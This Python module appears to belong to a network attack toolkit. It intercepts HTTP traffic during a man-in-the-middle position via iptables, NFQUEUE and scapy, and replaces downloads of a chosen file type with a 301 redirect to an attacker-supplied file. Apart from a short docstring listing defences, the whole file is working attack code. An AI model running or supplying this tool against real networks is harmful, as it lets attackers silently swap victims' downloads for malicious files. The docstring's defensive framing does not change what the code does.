"""File interceptor / download replacer.

While man-in-the-middle, watches HTTP requests for a target file type and
replaces the server's response with an HTTP 301 redirect to an
attacker-supplied file. Classic demo of why unsigned downloads over HTTP are
dangerous.

Defence: HTTPS downloads, signature/hash verification, and software that
updates over authenticated channels.
"""

from __future__ import annotations

import subprocess

import scapy.all as scapy

from ..console import console
from ._nfqueue import require_nfqueue


def _build_handler(file_type: str, replace_url: str, ack_list: list[int]):
    def process(packet) -> None:
        scapy_packet = scapy.IP(packet.get_payload())
        try:
            if scapy_packet.haslayer(scapy.Raw):
                if scapy_packet[scapy.TCP].dport == 80:
                    if file_type in str(scapy_packet[scapy.Raw].load):
                        ack_list.append(scapy_packet[scapy.TCP].ack)
                        console.print(f"[accent][+] {file_type} request seen[/accent]")
                elif scapy_packet[scapy.TCP].sport == 80:
                    if scapy_packet[scapy.TCP].seq in ack_list:
                        ack_list.remove(scapy_packet[scapy.TCP].seq)
                        console.print(f"[err][+] Replacing download -> {replace_url}[/err]")
                        scapy_packet[scapy.Raw].load = (
                            f"HTTP/1.1 301 Moved Permanently\nLocation: {replace_url}\n\n"
                        )
                        del scapy_packet[scapy.IP].len
                        del scapy_packet[scapy.IP].chksum
                        del scapy_packet[scapy.TCP].chksum
                        packet.set_payload(bytes(scapy_packet))
        except IndexError:
            pass
        packet.accept()

    return process


def run(
    file_type: str,
    replace_url: str,
    chains: list[str] | None = None,
    queue_num: int = 0,
) -> None:
    """Replace downloads of *file_type* with a redirect to *replace_url*."""
    NetfilterQueue = require_nfqueue()
    chains = chains or ["FORWARD"]
    for chain in chains:
        subprocess.call(["iptables", "-I", chain, "-j", "NFQUEUE", "--queue-num", str(queue_num)])
        console.print(f"[info]Hooked {chain} -> NFQUEUE {queue_num}.[/info]")

    queue = NetfilterQueue()
    queue.bind(queue_num, _build_handler(file_type, replace_url, []))
    console.print(f"[info]Intercepting '{file_type}' downloads — Ctrl+C to stop.[/info]")
    try:
        queue.run()
    except KeyboardInterrupt:
        console.print("\n[warn]Stopping — flushing iptables...[/warn]")
    finally:
        subprocess.call(
            "iptables --flush; iptables --table nat --flush; "
            "iptables --delete-chain; iptables --table nat --delete-chain; "
            "iptables -P FORWARD ACCEPT",
            shell=True,
        )
        console.print("[ok]iptables restored. Done.[/ok]")
